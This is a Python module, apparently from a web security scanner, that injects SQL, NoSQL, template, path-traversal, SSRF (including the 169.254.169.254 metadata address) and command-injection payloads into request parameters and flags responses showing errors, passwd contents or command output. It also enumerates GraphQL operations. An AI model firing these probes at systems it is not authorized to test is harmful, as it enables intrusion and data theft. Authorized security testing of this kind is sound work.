from __future__ import annotations
import json,re,asyncio,time
from dataclasses import dataclass
from typing import Any
import httpx
from backend.app.engine import ToolResult

PAYLOADS={
 'sqli':["'",'"',"' OR '1'='1","1 AND 1=2"],
 'nosqli':['{"$ne":null}','{"$regex":".*"}'],
 'ssti':['{{7*7}}','${7*7}','<%= 7*7 %>'],
 'traversal':['../../../../etc/passwd','..%2f..%2f..%2fetc%2fpasswd'],
 'ssrf':['http://127.0.0.1/','http://169.254.169.254/'],
 'cmdi':[';id','$(id)','|whoami'],
}

@dataclass
class Diff:
    status_changed:bool
    length_delta:int
    timing_ratio:float
    indicators:list[str]

def compare(base:httpx.Response,test:httpx.Response,base_elapsed:float,test_elapsed:float)->Diff:
    body=test.text[:200000];inds=[]
    for pat,name in [(r'(?i)(sql syntax|sqlite|postgres|mysql|ora-\d+)','sql_error'),(r'uid=\d+','command_output'),(r'root:.*:0:0:','passwd_file'),(r'(?i)(template|jinja|freemarker|velocity).*error','template_error')]:
        if re.search(pat,body):inds.append(name)
    ratio=(test_elapsed/base_elapsed) if base_elapsed>0 else 0
    return Diff(base.status_code!=test.status_code,len(test.content)-len(base.content),ratio,inds)

async def request(client:httpx.AsyncClient,method,url,headers,body)->tuple[httpx.Response,float]:
    t=time.perf_counter();r=await client.request(method,url,headers=headers,json=body if isinstance(body,(dict,list)) else None,content=body if isinstance(body,str) else None);return r,time.perf_counter()-t

async def parameter_probe(method:str,url:str,headers:dict,body:dict,parameter:str,payloads:list[str],proxy=None,verify=True)->ToolResult:
    results=[]
    try:
        async with httpx.AsyncClient(proxy=proxy,verify=verify,timeout=30,follow_redirects=False) as c:
            base,bt=await request(c,method,url,headers,body)
            for payload in payloads[:100]:
                b=json.loads(json.dumps(body));b[parameter]=payload
                r,rt=await request(c,method,url,headers,b);d=compare(base,r,bt,rt)
                results.append({'payload':payload,'status':r.status_code,'length':len(r.content),'elapsed':rt,'diff':d.__dict__,'body_preview':r.text[:1000]})
        interesting=[x for x in results if x['diff']['status_changed'] or x['diff']['indicators'] or abs(x['diff']['length_delta'])>200 or x['diff']['timing_ratio']>3]
        return ToolResult(facts={'baseline':{'status':base.status_code,'length':len(base.content),'elapsed':bt},'attempts':results,'interesting':interesting})
    except Exception as e:return ToolResult(status='error',limitations=[str(e)])

def graphql_operations(schema:dict)->ToolResult:
    ops=[]
    try:
        types=schema.get('data',{}).get('__schema',{}).get('types',[])
        tmap={x.get('name'):x for x in types}
        roots=schema.get('data',{}).get('__schema',{})
        for kind,key in [('query','queryType'),('mutation','mutationType'),('subscription','subscriptionType')]:
            name=(roots.get(key) or {}).get('name');typ=tmap.get(name,{})
            for f in typ.get('fields') or []:ops.append({'kind':kind,'name':f.get('name'),'args':[a.get('name') for a in f.get('args') or []],'return_type':f.get('type')})
        return ToolResult(facts={'operations':ops,'counts':{k:sum(1 for x in ops if x['kind']==k) for k in ('query','mutation','subscription')}})
    except Exception as e:return ToolResult(status='error',limitations=[str(e)])
